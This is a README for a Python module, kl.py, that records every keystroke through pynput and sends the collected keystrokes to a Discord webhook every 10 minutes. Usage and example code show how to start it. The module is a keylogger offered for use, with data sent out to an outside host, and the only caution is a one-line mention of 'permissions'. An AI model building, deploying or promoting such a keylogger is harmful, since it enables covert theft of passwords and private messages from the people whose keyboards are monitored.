# kl.py

This module provides a function to send keystrokes to a webhook URL.

## Dependencies

The following dependencies are required to use this module:
- `time`
- `requests`
- `pynput`

Make sure to install them using the package manager of your choice.

## Usage

To use this module, follow these steps:

1. Import the module:

   ```python
   import kl
   ```

2. Set the webhook URL you want to send the keystrokes to:

   ```python
   webhook_url = 'https://discord.com/api/webhooks/your_webhook_url'
   ```

   Replace `your_webhook_url` with the actual URL of your webhook.

3. Call the `send_keystrokes_to_webhook` function with the webhook URL:

   ```python
   kl.send_keystrokes_to_webhook(webhook_url)
   ```

   This function starts listening to keyboard events and sends the collected keystrokes to the specified webhook URL. The keystrokes will be sent every 10 minutes.

That's it! You can now use the `kl` module to send keystrokes to a webhook URL.

**Note:** Make sure you have the necessary permissions and valid webhook URL before using this module.

## Example

Here's an example of how to use the `kl` module:

```python
import kl

webhook_url = 'https://discord.com/api/webhooks/your_webhook_url'
kl.send_keystrokes_to_webhook(webhook_url)
```

Remember to replace `your_webhook_url` with the actual URL of your webhook.

